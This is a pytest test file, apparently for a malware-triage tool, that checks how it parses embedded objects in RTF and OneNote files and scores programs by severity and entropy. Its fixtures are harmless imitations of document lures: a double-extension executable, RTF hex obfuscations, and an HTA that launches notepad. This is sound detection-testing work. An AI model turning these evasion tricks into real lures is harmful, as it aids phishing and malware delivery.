def test_an_object_that_updates_itself_on_open_is_said(write):
    keys = _rtf_keys(analyse(write("a.rtf", build_rtf([_package("notes.txt")], update=True))))
    assert keys["rtf_object_autoupdate"]["severity"] == "low"


@pytest.mark.parametrize("options", [
    {"wrap": 64},
    {"junk": b" "},
    {"junk": b"\r\n"},
    {"junk": b"\\par "},
    {"junk": b"{\\*\\shp 0123}"},
    {"junk": b"\\'20"},
    {"junk": b"{}"},
    {"junk": b"\\u1234 "},
    {"header": b"{\\rtxa"},
])
def test_the_hex_is_read_through_what_word_skips(write, options):
    doc = build_rtf([_package("invoice.pdf.exe", build_pe())], **options)
    report = analyse(write("a.rtf", doc))
    assert report.data["filetype"]["family"] == "rtf"
    assert "rtf_embedded_executable" in _rtf_keys(report)
    assert report.children[0].data["filetype"]["family"] == "pe"


def test_bin_inserts_raw_bytes_where_it_stands():
    payload = ole1_object("Package", package_native("a.exe", b"MZ" + b"\x7b\x7d" * 40))
    digits = payload.hex().encode()
    doc = (b"{\\rtf1{\\object\\objemb{\\*\\objdata " + digits[:40]
           + b"\\bin" + str(len(payload) - 20).encode() + b" " + payload[20:] + b"}}}")
    found = rtf_module.objects(doc, 1 << 26, [])
    assert bytes(found[0].data) == payload and found[0].package_name == "a.exe"


def test_an_odd_hex_digit_at_the_end_is_dropped():
    payload = ole1_object("Package", package_native("a.txt", b"x"))
    doc = b"{\\rtf1{\\object{\\*\\objdata " + payload.hex().encode() + b"f}}}"
    assert bytes(rtf_module.objects(doc, 1 << 26, [])[0].data) == payload


def test_objdata_outside_an_object_is_still_read():
    payload = ole1_object("Package", package_native("a.exe", build_pe()))
    doc = b"{\\rtf1 {\\*\\objdata " + payload.hex().encode() + b"}}"
    found = rtf_module.objects(doc, 1 << 26, [])
    assert len(found) == 1 and found[0].package_name == "a.exe"


def test_a_linked_object_has_no_native_data():
    payload = ole1_object("Word.Document.8", b"", linked=True)
    found = rtf_module.objects(b"{\\rtf1{\\object\\objlink{\\*\\objdata "
                               + payload.hex().encode() + b"}}}", 1 << 26, [])
    assert found[0].describe()["format"] == "linked" and found[0].native == b""


def test_a_package_label_that_climbs_out_is_staged_by_its_last_part(write):
    report = analyse(write("a.rtf", build_rtf([_package("..\\..\\x.exe", build_pe())])))
    assert report.children[0].filename == "x.exe"
    assert "archive_path_traversal" not in {f["key"] for f in report.findings}


def test_the_number_of_objects_is_bounded():
    one = _package("a.txt")
    problems = []
    found = rtf_module.objects(build_rtf([one] * 70), 1 << 26, problems)
    assert len(found) == rtf_module._MAX_OBJECTS
    assert any("more than" in p for p in problems)


def test_decoded_object_data_is_bounded():
    problems = []
    found = rtf_module.objects(build_rtf([_package("a.bin", b"\x00" * 50000)]), 4096, problems)
    assert len(found[0].data) == 4096
    assert any("past the limit" in p for p in problems)


def test_nesting_is_bounded():
    problems = []
    rtf_module.objects(b"{\\rtf1" + b"{" * 5000 + b"}" * 5000 + b"}", 1 << 20, problems)
    assert any("nested deeper" in p for p in problems)


def test_a_header_that_is_not_rtf_is_not_rtf(write):
    assert analyse(write("a.txt", b"{\\pard hello}")).data["filetype"]["family"] != "rtf"


def test_every_truncation_and_mutation_of_an_rtf_is_read_without_raising():
    whole = build_rtf([_package("invoice.pdf.exe", build_pe()), _equation()], wrap=60,
                      junk=b"{\\*\\x}")
    rng = random.Random(5)
    started = time.perf_counter()
    for end in range(0, len(whole), 97):
        rtf_module.members(whole[:end], 1 << 24, [])
    for _ in range(1500):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 8)):
            data[rng.randrange(len(data))] = rng.choice(b"{}\\0123456789abcdef \r\n*'")
        found, payloads = rtf_module.members(bytes(data), 1 << 24, [])
        list(payloads)
    assert time.perf_counter() - started < 60


def test_a_large_document_of_tiny_tokens_is_read_in_bounded_time():
    doc = b"{\\rtf1" + b"\\par " * 400_000 + b"}"
    started = time.perf_counter()
    rtf_module.objects(doc, 1 << 20, [])
    assert time.perf_counter() - started < 10


def test_the_reader_agrees_with_rtfobj():
    """oletools' rtfobj, where it is installed, on the obfuscations both
    handle. Where they part, `{\\*\\x ...}` inside the hex, rtfobj reads
    nothing and this reader skips the ignorable destination as Word does."""
    rtfobj = pytest.importorskip("oletools.rtfobj")
    for options in ({}, {"wrap": 64}, {"junk": b" \\par "}, {"junk": b"\\'20"},
                    {"header": b"{\\rtxa"}, {"update": True, "rtf_class": False}):
        doc = build_rtf([_package("invoice.pdf.exe", build_pe()), _equation()], **options)
        mine = rtf_module.objects(doc, 1 << 26, [])
        parser = rtfobj.RtfObjParser(doc)
        parser.parse()
        theirs = parser.objects
        assert len(mine) == len(theirs) == 2
        assert theirs[0].filename == mine[0].package_name
        assert theirs[0].olepkgdata == mine[0].package_data
        assert theirs[1].oledata == mine[1].native
        assert theirs[1].class_name.decode() == mine[1].class_name


def test_a_destination_group_inside_the_hex_is_skipped():
    """`{\\pict ...}` is a picture wherever it sits; its digits are not the
    object's."""
    doc = build_rtf([_package("invoice.pdf.exe", build_pe())], junk=b"{\\pict 0123}")
    assert rtf_module.objects(doc, 1 << 26, [])[0].package_name == "invoice.pdf.exe"


def test_a_hex_pair_split_by_junk_is_joined():
    payload = ole1_object("Package", package_native("a.exe", build_pe()))
    digits = payload.hex().encode()
    mangled = b" \\par ".join(digits[i:i + 3] for i in range(0, len(digits), 3))
    found = rtf_module.objects(b"{\\rtf1{\\object{\\*\\objdata " + mangled + b"}}}", 1 << 26, [])
    assert bytes(found[0].data) == payload


def test_an_object_marked_as_a_link_is_a_link_without_its_data():
    found = rtf_module.objects(b"{\\rtf1{\\object\\objautlink{\\*\\objclass Word.Document.8}}}",
                               1 << 20, [])
    assert found[0].describe()["format"] == "linked"


def test_a_second_objdata_in_one_object_is_an_object_of_its_own():
    one = ole1_object("Package", package_native("a.txt", b"x")).hex().encode()
    two = ole1_object("Package", package_native("b.txt", b"y")).hex().encode()
    doc = b"{\\rtf1{\\object{\\*\\objdata " + one + b"}{\\*\\objdata " + two + b"}}}"
    assert [o.package_name for o in rtf_module.objects(doc, 1 << 20, [])] == ["a.txt", "b.txt"]


def test_package_data_with_a_leading_size_is_read():
    native = package_native("a.exe", build_pe())
    payload = ole1_object("Package", struct.pack("<I", len(native)) + native)
    found = rtf_module.objects(b"{\\rtf1{\\object{\\*\\objdata " + payload.hex().encode() + b"}}}",
                               1 << 26, [])
    assert found[0].package_name == "a.exe"


def test_what_follows_a_linked_objects_header_is_not_native_data():
    """A linked object's header goes on with a network name and update
    options, not a native data size; read as one, it would be garbage."""
    payload = ole1_object("Word.Document.8", b"", linked=True) + struct.pack("<I", 8) + b"\\\\srv\\x\x00"
    found = rtf_module.objects(b"{\\rtf1{\\object\\objlink{\\*\\objdata "
                               + payload.hex().encode() + b"}}}", 1 << 20, [])
    assert found[0].native == b"" and found[0].problems == []


# v0.7.10: a sample that stays put when its directory changes.

def test_files_added_to_a_directory_displace_at_most_as_many_from_the_sample(tmp_path):
    """66 files added to 13,111 replaced more than half of a 2,000 file
    sample under the seeded random draw. Ranked by path, each new file
    either takes one place or none."""
    before = [("benign", tmp_path / f"f{i:05d}.dll") for i in range(1000)]
    added = [("benign", tmp_path / f"new{i:03d}.dll") for i in range(30)]
    first = set(corpus_module.sample(before, limit=200))
    second = set(corpus_module.sample(before + added, limit=200))
    assert len(first - second) <= 30
    assert len(first & second) >= 170


def test_files_removed_from_a_directory_free_only_their_places(tmp_path):
    items = [("benign", tmp_path / f"f{i:05d}.dll") for i in range(1000)]
    first = corpus_module.sample(items, limit=200)
    gone = set(first[:15])
    second = set(corpus_module.sample([i for i in items if i not in gone], limit=200))
    assert set(first) - gone <= second
    assert len(second) == 200


def test_the_order_files_are_listed_in_does_not_change_the_sample(tmp_path):
    items = [("benign", tmp_path / f"f{i:05d}.dll") for i in range(500)]
    shuffled = list(items)
    random.Random(3).shuffle(shuffled)
    assert corpus_module.sample(items, limit=50) == corpus_module.sample(shuffled, limit=50)


def test_one_directory_spelled_two_ways_is_one_sample():
    upper = [("benign", Path(f"C:\\Program Files\\App\\F{i:04d}.DLL")) for i in range(300)]
    lower = [("benign", Path(f"c:/program files/app/f{i:04d}.dll")) for i in range(300)]
    pick = lambda items: [str(p).replace("\\", "/").casefold() for _, p in corpus_module.sample(items, limit=40)]
    assert sorted(pick(upper)) == sorted(pick(lower))


# v0.7.11: files embedded in OneNote sections. Every "lure" here is harmless
# bytes: the program is `build_pe()`, the scripts start notepad, and nothing
# runs anything.

from maltriage.fixtures import (build_onenote, onenote_declaration, onenote_guid,
                                onenote_reference)
from maltriage import onenote as onenote_module

_HTA = b'<html><script language="VBScript">CreateObject("WScript.Shell").Run "notepad.exe"</script></html>'


def _one_keys(report):
    return {f["key"]: f for f in report.findings if f["key"].startswith("onenote_")}


def test_a_section_is_recognised_by_its_format_guid(write):
    report = analyse(write("a.one", build_onenote([(".pdf", b"%PDF-1.4\n")])))
    assert report.data["filetype"]["family"] == "onenote"


def test_an_embedded_hta_is_staged_named_and_at_the_gate(write):
    report = analyse(write("a.one", build_onenote([(".hta", _HTA)])))
    keys = _one_keys(report)
    assert keys["onenote_runnable_file"]["severity"] == "medium"
    assert ".hta" in keys["onenote_runnable_file"]["detail"]
    assert report.children[0].filename == "embedded file 1.hta"


def test_an_embedded_program_is_analysed_as_one(write):
    report = analyse(write("a.one", build_onenote([(".exe", build_pe())])))
    assert "onenote_runnable_file" in _one_keys(report)
    assert report.children[0].data["filetype"]["family"] == "pe"


def test_an_attached_pdf_is_an_attachment_and_nothing_more(write):
    report = analyse(write("a.one", build_onenote([(".pdf", b"%PDF-1.4\n" + b"x" * 200)])))
    keys = _one_keys(report)
    assert set(keys) == {"onenote_embedded_file"} and keys["onenote_embedded_file"]["severity"] == "low"
    assert not at_gate(report, "medium")


def test_a_program_filed_with_a_document_extension_is_the_childs_mismatch(write):
    """OneNote opens by extension, so a program named `.pdf` does not run
    from the page; it is still a program wearing a document's name, and
    the child says so as it would for a ZIP member."""
    report = analyse(write("a.one", build_onenote([(".pdf", build_pe())])))
    assert set(_one_keys(report)) == {"onenote_embedded_file"}
    assert "extension_mismatch" in {f["key"] for f in report.children[0].findings}


def test_each_file_keeps_its_own_extension(write):
    report = analyse(write("a.one", build_onenote([(".png", b"\x89PNG\r\n\x1a\n" + b"\0" * 64),
                                                   (".bat", b"@echo off\r\nstart notepad\r\n"),
                                                   (".docx", b"PK\x03\x04" + b"\0" * 64)])))
    assert [c.filename for c in report.children] == [
        "embedded file 1.png", "embedded file 2.bat", "embedded file 3.docx"]
    assert _one_keys(report)["onenote_runnable_file"]["evidence"][0]["value"] == 1


@pytest.mark.parametrize("stp_format", range(4))
@pytest.mark.parametrize("cb_format", range(4))
def test_the_reference_is_read_in_every_format(stp_format, cb_format):
    data = build_onenote([(".hta", _HTA), (".pdf", b"%PDF")], stp_format=stp_format,
                         cb_format=cb_format)
    problems = []
    found = onenote_module.files(data, problems)
    assert [f.extensions for f in found] == [[".hta"], [".pdf"]] and problems == []
    assert data[found[0].offset:found[0].offset + found[0].length] == _HTA


def test_a_node_that_is_not_a_reference_names_nothing():
    """The GUID alone is not enough: the node before it must say 0x094."""
    data = build_onenote([(".hta", _HTA)], node_id=0x095)
    found = onenote_module.files(data, [])
    assert found[0].extensions == [] and onenote_module.member_name(found[0]) == "embedded file 1"


def test_a_file_with_no_declaration_is_still_staged(write):
    report = analyse(write("a.one", build_onenote([(".hta", _HTA)], reference=False)))
    assert report.children[0].filename == "embedded file 1"
    assert set(_one_keys(report)) == {"onenote_embedded_file"}


def test_a_missing_footer_is_said_and_the_file_still_read():
    problems = []
    found = onenote_module.files(build_onenote([(".hta", _HTA)], footer=False), problems)
    assert found[0].length == len(_HTA) and not found[0].footer
    assert any("no footer" in p for p in problems)


def test_a_length_past_the_end_is_cut_to_the_section():
    data = build_onenote([(".exe", build_pe())], lengths={0: 1 << 40})
    problems = []
    found = onenote_module.files(data, problems)
    assert found[0].offset + found[0].length == len(data)
    assert any("past the end" in p for p in problems)


def test_a_section_inside_a_section_is_the_members_to_read(write):
    """The inner section's structures are inside the outer one's file, and
    are read when that member is analysed, not as the outer's own."""
    inner = build_onenote([(".exe", build_pe())])
    data = build_onenote([(".one", inner), (".pdf", b"%PDF")])
    found = onenote_module.files(data, [])
    assert [f.extensions for f in found] == [[".one"], [".pdf"]]
    report = analyse(write("a.one", data))
    assert report.children[0].data["filetype"]["family"] == "onenote"
    assert "onenote_runnable_file" in _one_keys(report.children[0])
    assert "onenote_runnable_file" not in _one_keys(report)


def test_a_declaration_hidden_in_a_file_cannot_rename_it():
    """Bytes inside an embedded file are that file's, not the section's:
    a decoy declaring `.txt` for the same GUID is not read."""
    decoy = (struct.pack("<I", 45) + f"<ifndf>{onenote_guid(1)}".encode("utf-16-le")
             + struct.pack("<I", 4) + ".txt".encode("utf-16-le"))
    data = build_onenote([(".hta", _HTA + decoy)])
    assert onenote_module.files(data, [])[0].extensions == [".hta"]


def test_two_extensions_for_one_file_are_both_kept(write):
    data = build_onenote([(".txt", b"hello")])
    extra = (struct.pack("<I", 45) + f"<ifndf>{onenote_guid(1)}".encode("utf-16-le")
             + struct.pack("<I", 4) + ".hta".encode("utf-16-le"))
    problems = []
    found = onenote_module.files(data + extra, problems)
    assert found[0].extensions == [".txt", ".hta"]
    assert onenote_module.member_name(found[0]) == "embedded file 1.txt"
    assert any("more than one extension" in p for p in problems)
    # Whichever OneNote believes, the runnable one is at the gate.
    assert "onenote_runnable_file" in _one_keys(analyse(write("a.one", data + extra)))


@pytest.mark.parametrize("extension", ["../../x.exe", ".h‮at", ".exe\0", "a" * 70, ""])
def test_an_extension_that_is_not_one_is_dropped(extension):
    found = onenote_module.files(build_onenote([(extension, b"data")]), [])
    assert found[0].extensions in ([], [""])
    assert onenote_module.member_name(found[0]) == "embedded file 1"


def test_the_number_of_files_is_bounded():
    problems = []
    found = onenote_module.files(build_onenote([(".txt", b"x")] * 300), problems)
    assert len(found) == onenote_module._MAX_FILES
    assert any("more than" in p for p in problems)


def test_a_section_longer_than_the_cap_is_read_to_it(write):
    data = build_onenote([(".hta", _HTA)]) + b"\0" * 5000
    report = analyse(write("a.one", data), config={**DEFAULT_CONFIG, "onenote_max_bytes": 2048})
    assert any("read the first 2048" in p for p in report.data["archive"]["parse_errors"])
    assert "onenote_runnable_file" in _one_keys(report)


def test_every_truncation_and_mutation_of_a_section_is_read_without_raising():
    whole = build_onenote([(".hta", _HTA), (".exe", build_pe()), (".pdf", b"%PDF")],
                          stp_format=2, cb_format=3)
    rng = random.Random(11)
    started = time.perf_counter()
    for end in range(0, len(whole), 53):
        onenote_module.files(whole[:end], [])
    for _ in range(1500):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 8)):
            data[rng.randrange(len(data))] = rng.randrange(256)
        for item in onenote_module.files(bytes(data), []):
            assert 0 <= item.offset and item.offset + item.length <= len(data)
            onenote_module.member_name(item)
    assert time.perf_counter() - started < 60


def test_many_declarations_are_read_in_bounded_time_and_cannot_crowd_one_out():
    """Filler declarations before the real one: every declaration is read,
    and only those naming a file that was found are kept."""
    filler = b"".join(onenote_declaration(1000 + i, ".txt") for i in range(50_000))
    data = build_onenote([(".hta", _HTA)])
    started = time.perf_counter()
    found = onenote_module.files(data + filler, [])
    assert time.perf_counter() - started < 10
    assert found[0].extensions == [".hta"]


def _offset_of_first_store(data):
    return data.index(onenote_module.STORE_HEADER)


@pytest.mark.parametrize("claimed", [(1, 0), (0, 1), (3, 2)])
def test_a_node_whose_header_disagrees_with_its_layout_is_not_believed(claimed):
    data = build_onenote([(".hta", _HTA)], header_formats=claimed)
    assert onenote_module.files(data, [])[0].extensions == []


def test_a_reference_hidden_in_a_file_cannot_rename_another():
    """A node inside file 2's bytes, pointing file 2 at file 1's GUID and so
    at `.txt`, is file 2's content and not the section's."""
    plain = build_onenote([(".txt", b"x" * 8), (".hta", _HTA)])
    second = onenote_module.files(plain, [])[1].offset - 36
    decoy = onenote_reference(second, 100, 1)
    data = build_onenote([(".txt", b"x" * 8), (".hta", _HTA + decoy)])
    problems = []
    assert onenote_module.files(data, problems)[1].extensions == [".hta"]
    assert problems == []


def _named_twice(first, second):
    """File 1 declared once as `first`, and a second GUID, declared as
    `second`, referencing the same data store object."""
    data = build_onenote([(first, b"hello")])
    at = _offset_of_first_store(data)
    return data + onenote_reference(at, 100, 2) + onenote_declaration(2, second)


def test_one_file_under_two_names_takes_both_names_extensions():
    found = onenote_module.files(_named_twice(".txt", ".hta"), [])
    assert found[0].extensions == [".txt", ".hta"]


def test_one_file_under_two_names_with_one_extension_has_it_once():
    problems = []
    found = onenote_module.files(_named_twice(".hta", ".hta"), problems)
    assert found[0].extensions == [".hta"] and problems == []


def test_the_names_one_file_is_referenced_under_are_bounded():
    data = build_onenote([(".txt", b"hello")])
    at = _offset_of_first_store(data)
    data += b"".join(onenote_reference(at, 100, 10 + i) + onenote_declaration(10 + i, ".hta")
                     for i in range(20))
    problems = []
    found = onenote_module.files(data, problems)
    assert found[0].extensions == [".txt", ".hta"]
    assert any("more than 8 names" in p for p in problems)


def test_a_reference_to_where_no_file_is_names_nothing():
    data = build_onenote([(".txt", b"hello")], reference=False)
    data += onenote_reference(_offset_of_first_store(data) + 8, 100, 1)
    assert onenote_module.files(data, [])[0].extensions == []


def test_a_files_bytes_are_published_as_a_member_extent(write):
    """The section's bytes past its files' are the YARA extractor's; a match
    wholly inside an embedded file is that member's."""
    data = build_onenote([(".exe", build_pe())])
    ctx = {"family": "onenote"}
    archives_module.ArchiveExtractor().parse(write("a.one", data), ctx, DEFAULT_CONFIG)
    assert ctx["member_extents"] == [(data.index(b"MZ"), len(build_pe()))]


def test_a_node_whose_size_disagrees_with_its_formats_is_not_believed():
    """Written as formats (1, 0), 28 bytes, with a size field saying 32. Read
    by its formats it is a good reference; its size says it is not one."""
    data = build_onenote([(".hta", _HTA)], reference=False)
    body = (struct.pack("<II", _offset_of_first_store(data), 100)
            + uuid.UUID(onenote_guid(1)).bytes_le)
    header = 0x094 | (32 << 10) | (1 << 23) | (0 << 25) | (1 << 27)
    lying = data + struct.pack("<I", header) + body
    assert onenote_module.files(lying, [])[0].extensions == []
    honest = data + onenote_reference(_offset_of_first_store(data), 100, 1, stp_format=1)
    assert onenote_module.files(honest, [])[0].extensions == [".hta"]


def test_only_references_to_found_files_are_kept():
    data = build_onenote([(".txt", b"hello")])
    at = _offset_of_first_store(data)
    data += onenote_reference(at + 4096, 100, 5)
    assert set(onenote_module._references(data, {at})) == {at}


def test_one_file_referenced_by_many_revisions_is_one_name():
    """A section that has been edited references one object from each
    revision; the same GUID many times is one name, not many."""
    data = build_onenote([(".txt", b"hello")])
    data += onenote_reference(_offset_of_first_store(data), 100, 1) * 20
    problems = []
    assert onenote_module.files(data, problems)[0].extensions == [".txt"]
    assert problems == []


def test_only_declarations_for_wanted_files_are_kept_and_each_once():
    one = uuid.UUID(onenote_guid(1)).bytes_le
    data = (onenote_declaration(1, ".hta") * 3 + onenote_declaration(2, ".txt"))
    assert onenote_module.declarations(data, {one}) == {one: [".hta"]}


# v0.7.12: a key is reported at the severity it fired at, file by file.

class _Mixed(_Probe):
    """`mixed` at the severity a file's last four bytes name, and `other`
    at medium on files ending `BOTH`, so a key's severity varies by file the
    way `secret_candidate`'s varies by rule."""

    name = "mixed"

    def findings(self, data, config):
        tail = bytes.fromhex(data["tail"])
        severity = {b"MEDI": "medium", b"LOWW": "low", b"BOTH": "medium",
                    b"INFO": "info"}.get(tail)
        out = [mk_finding(self.name, "mixed", "x", severity)] if severity else []
        if tail == b"BOTH":
            out.append(mk_finding(self.name, "other", "x", "medium"))
        return out


def _mixed_corpus(tmp_path, tails):
    benign = tmp_path / "benign"
    benign.mkdir(parents=True)
    for index, tail in enumerate(tails):
        (benign / f"f{index:03d}.bin").write_bytes(b"x" * 20 + str(index).encode() + tail)
    return corpus_module.scan_corpus(tmp_path, extractors=[HashExtractor(), _Mixed()],
                                     per_file=True)


def test_a_key_is_counted_at_the_severity_it_fired_at(tmp_path):
    """Program Files read `medium secret_candidate 7.5%` when 148 of its 150
    files carried it at low: the key was shown at its worst anywhere."""
    result = _mixed_corpus(tmp_path, [b"MEDI"] * 2 + [b"LOWW"] * 6 + [b"PLAN"] * 12)
    outcome = result.keys["mixed"]
    assert outcome.fired["benign"] == 8 and outcome.severity == "medium"
    assert outcome.by_severity["benign"] == {"medium": 2, "low": 6}
    assert outcome.at_gate("benign") == 2
    text = corpus_module.render(result)
    assert re.search(r"medium  mixed\s+benign 10\.0%", text)
    assert re.search(r"low  mixed\s+benign 30\.0%", text)
    assert not re.search(r"medium  mixed\s+benign 40\.0%", text)
    keys = result.to_dict()["keys"]["mixed"]
    assert keys["by_severity"] == {"benign": {"medium": 2, "low": 6}}
    assert list(keys["by_severity"]["benign"]) == ["medium", "low"]


def test_a_key_of_one_severity_is_one_row_as_before(tmp_path):
    result = _mixed_corpus(tmp_path, [b"LOWW"] * 3 + [b"PLAN"])
    rows = [line for line in corpus_module.render(result).splitlines()
            if re.search(r"\bmixed\b", line)]
    assert len(rows) == 1 and rows[0].split()[:3] == ["low", "mixed", "benign"]


def test_a_mixed_key_is_on_both_sides_of_the_counterfactual(tmp_path):
    """Each side counted over the files where the key fired on that side:
    lowering it frees the files it alone holds, raising its low firings
    flags the files nothing else holds."""
    result = _mixed_corpus(tmp_path, [b"MEDI"] * 2 + [b"BOTH"] * 3 + [b"LOWW"] * 6
                           + [b"PLAN"] * 9)
    analysis = corpus_module.counterfactual(result)
    lowering, raising = analysis["lowering"]["mixed"], analysis["raising"]["mixed"]
    assert lowering["severity"] == "medium" and lowering["benign_files_fired_on"] == 5
    assert lowering["benign_files_it_alone_flags"] == 2
    assert raising["severity"] == "low" and raising["benign_files_fired_on"] == 6
    assert raising["benign_files_it_would_newly_flag"] == 6
    assert raising["false_positive_rate_after"] == round((5 + 6) / 20, 4)
    text = corpus_module.render_counterfactual(result)
    assert "medium  mixed" in text and "low  mixed" in text


def test_info_and_low_are_both_below_the_gate(tmp_path):
    result = _mixed_corpus(tmp_path, [b"INFO"] * 2 + [b"LOWW"] * 3)
    analysis = corpus_module.counterfactual(result)
    assert "mixed" not in analysis["lowering"]
    assert analysis["raising"]["mixed"]["severity"] == "low"
    assert analysis["raising"]["mixed"]["benign_files_fired_on"] == 5


def test_a_file_record_says_which_keys_hold_it(tmp_path):
    result = _mixed_corpus(tmp_path, [b"MEDI", b"LOWW", b"BOTH"])
    held = sorted(tuple(r["gate_keys"]) for r in result.per_file)
    assert held == [(), ("mixed",), ("mixed", "other")]


# v0.7.13: what a severity change would do to recall.

def _labelled_mixed_corpus(tmp_path, benign_tails, malicious_tails):
    for label, tails in (("benign", benign_tails), ("malicious", malicious_tails)):
        directory = tmp_path / label
        directory.mkdir(parents=True)
        for index, tail in enumerate(tails):
            (directory / f"f{index:03d}.bin").write_bytes(
                label.encode() + b"x" * 20 + str(index).encode() + tail)
    return corpus_module.scan_corpus(tmp_path, extractors=[HashExtractor(), _Mixed()],
                                     per_file=True)


def test_lowering_a_key_says_which_malicious_files_it_alone_catches(tmp_path):
    """The question entropy_hotspot is waiting on: demoting it frees 289 of
    2,000 benign programs, and what it would miss needs the other label."""
    result = _labelled_mixed_corpus(tmp_path, [b"MEDI"] * 2 + [b"PLAN"] * 8,
                                    [b"MEDI"] * 3 + [b"BOTH"] * 2 + [b"PLAN"] * 5)
    row = corpus_module.counterfactual(result)["lowering"]["mixed"]
    assert row["benign_files_it_alone_flags"] == 2 and row["false_positive_rate_after"] == 0.0
    assert row["malicious_files_fired_on"] == 5
    assert row["malicious_files_it_alone_catches"] == 3
    assert row["recall_after"] == round((5 - 3) / 10, 4)
    text = corpus_module.render_counterfactual(result)
    assert "10 benign and 10 malicious" in text and "catching 50.0% of malicious" in text
    assert re.search(r"mixed .*unflags 2 -> 0\.0%; malicious: fires on 5, misses 3 -> recall 20\.0%",
                     text)


def test_raising_a_key_says_which_malicious_files_it_would_newly_catch(tmp_path):
    result = _labelled_mixed_corpus(tmp_path, [b"LOWW"] * 2 + [b"PLAN"] * 3,
                                    [b"LOWW"] * 4 + [b"BOTH"] + [b"PLAN"] * 3)
    analysis = corpus_module.counterfactual(result)
    row = analysis["raising"]["mixed"]
    assert row["benign_files_it_would_newly_flag"] == 2
    assert row["malicious_files_fired_on"] == 4
    assert row["malicious_files_it_would_newly_catch"] == 4
    assert row["recall_after"] == round((1 + 4) / 8, 4)


def test_a_key_firing_only_on_malicious_files_is_still_a_row(tmp_path):
    result = _labelled_mixed_corpus(tmp_path, [b"PLAN"] * 4, [b"MEDI"] * 2)
    row = corpus_module.counterfactual(result)["lowering"]["mixed"]
    assert row["benign_files_fired_on"] == 0 and row["malicious_files_it_alone_catches"] == 2
    assert row["recall_after"] == 0.0


def test_a_benign_only_counterfactual_reads_as_before(tmp_path):
    result = _mixed_corpus(tmp_path, [b"MEDI"] * 2 + [b"PLAN"] * 2)
    analysis = corpus_module.counterfactual(result)
    assert "recall_after" not in analysis["lowering"]["mixed"]
    text = corpus_module.render_counterfactual(result)
    assert "malicious" not in text and "counterfactual over 4 benign file(s)" in text


def test_the_malicious_counts_never_reach_the_benign_ones(tmp_path):
    alone = _mixed_corpus(tmp_path / "a", [b"MEDI"] * 2 + [b"LOWW"] * 3 + [b"PLAN"])
    both = _labelled_mixed_corpus(tmp_path / "b", [b"MEDI"] * 2 + [b"LOWW"] * 3 + [b"PLAN"],
                                  [b"MEDI"] * 4 + [b"LOWW"] * 5)
    for name in ("sole_cause", "would_newly_flag"):
        assert getattr(alone.keys["mixed"], name) == getattr(both.keys["mixed"], name)
    assert both.keys["mixed"].catches_alone == 4 and both.keys["mixed"].would_newly_catch == 5


# v0.7.14: entropy_hotspot in a program, by where its hot windows are.

from maltriage.pe import section_spans
from maltriage.fixtures import SECTION_DATA


def _quiet(size):
    pattern = bytes(range(32, 96)) + b"\x00" * 64
    return (pattern * (size // len(pattern) + 1))[:size]


def _blob_pe(where, certificate=None, name=".xyz"):
    """A quiet program with 96 KiB of random bytes in one place."""
    hot = random.Random(7).randbytes(96 * 1024)
    code = (".text", SECTION_CODE, b"\x90" * 0x400 + _quiet(0x2000))
    filler = _quiet(256 * 1024)
    sections = {
        "rdata": [code, (".rdata", SECTION_RDATA, filler + hot)],
        "data": [code, (".rdata", SECTION_RDATA, filler), (".data", SECTION_DATA, hot)],
        "named": [code, (".rdata", SECTION_RDATA, filler), (name, SECTION_RDATA, hot)],
        "overlay": [code, (".rdata", SECTION_RDATA, filler)],
    }[where]
    return build_pe(sections=sections, overlay=hot if where == "overlay" else b"",
                    certificate=certificate)


def _pe_hotspot(report):
    return next(f for f in report.findings if f["key"] == "entropy_hotspot")


def test_the_section_table_is_read_from_the_header():
    pe = _blob_pe("data")
    spans = section_spans(pe[:4096], len(pe))
    assert [name for name, _, _ in spans] == [".text", ".rdata", ".data"]
    assert all(0 < start < end <= len(pe) for _, start, end in spans)
    assert section_spans(pe[:0x100], len(pe)) is None
    assert section_spans(b"\x7fELF" + b"\x00" * 4000, 4004) is None


def test_a_claimed_range_past_the_end_is_clipped_to_the_file():
    pe = bytearray(_blob_pe("data"))
    spans = section_spans(bytes(pe[:4096]), len(pe))
    assert spans[-1][2] <= len(pe)
    assert section_spans(bytes(pe[:4096]), 0x1000) == [
        (n, min(s, 0x1000), min(e, 0x1000)) for n, s, e in spans if min(e, 0x1000) > min(s, 0x1000)]


# v0.7.30: data on disk past a section's virtual size, which no loader maps.

from maltriage.pe import mapped_length


def _hidden_pe(tail, loaded=False, stub=False):
    """A quiet program whose `.text` carries `tail` after its code, past its
    virtual size unless `loaded`. With `stub`, the code is small and the
    tail is most of the file."""
    code = b"\x90" * 0x400 + _quiet(0x2000 if stub else 256 * 1024)
    body = code + tail
    entry = (".text", SECTION_CODE, body) if loaded else (".text", SECTION_CODE, body, len(code))
    return build_pe(sections=[entry, (".rdata", SECTION_RDATA, _quiet(0x2000))])


def test_the_loader_maps_no_more_than_the_virtual_size_rounded_to_a_page():
    assert mapped_length(0x10000, 0) == 0x10000
    assert mapped_length(0x10000, 0x2001) == 0x3000
    assert mapped_length(0x10000, 0x3000) == 0x3000
    assert mapped_length(0x1000, 0x5000) == 0x1000


def test_a_sections_span_ends_where_the_loader_stops_mapping():
    pe = _hidden_pe(random.Random(1).randbytes(96 * 1024))
    spans = dict((n, (a, b)) for n, a, b in section_spans(pe[:4096], len(pe)))
    start, end = spans[".text"]
    code = 0x400 + 256 * 1024
    assert end - start == (code + 4095) // 4096 * 4096 < code + 96 * 1024


@needs_pefile
def test_a_payload_past_a_cool_sections_virtual_size_is_held(write):
    """Hidden in a large ordinary section, past what is mapped: until v0.7.30
    its hot windows counted as inside a standard section, constants a
    compiler put there, and were held only low."""
    report = analyse(write("a.exe", _hidden_pe(random.Random(2).randbytes(96 * 1024))))
    assert _pe_hotspot(report)["severity"] == "medium"
    assert report.data["entropy"]["hot_outside_standard_sections"] > 0
    hidden = next(f for f in report.findings if f["key"] == "unmapped_section_data")
    assert hidden["severity"] == "low" and ".text" in hidden["detail"]


def test_the_same_payload_mapped_is_still_judged_as_constants(write):
    report = analyse(write("a.exe", _hidden_pe(random.Random(2).randbytes(96 * 1024),
                                               loaded=True)))
    assert _pe_hotspot(report)["severity"] == "low"
    assert not any(f["key"] == "unmapped_section_data" for f in report.findings)


@needs_pefile
def test_a_stub_with_most_of_the_file_past_its_virtual_size_is_held(write):
    report = analyse(write("a.exe", _hidden_pe(random.Random(3).randbytes(512 * 1024),
                                               stub=True)))
    held = {f["key"] for f in report.findings if f["severity"] == "medium"}
    assert held & {"section_entropy_high", "entropy_hotspot"}


@needs_pefile
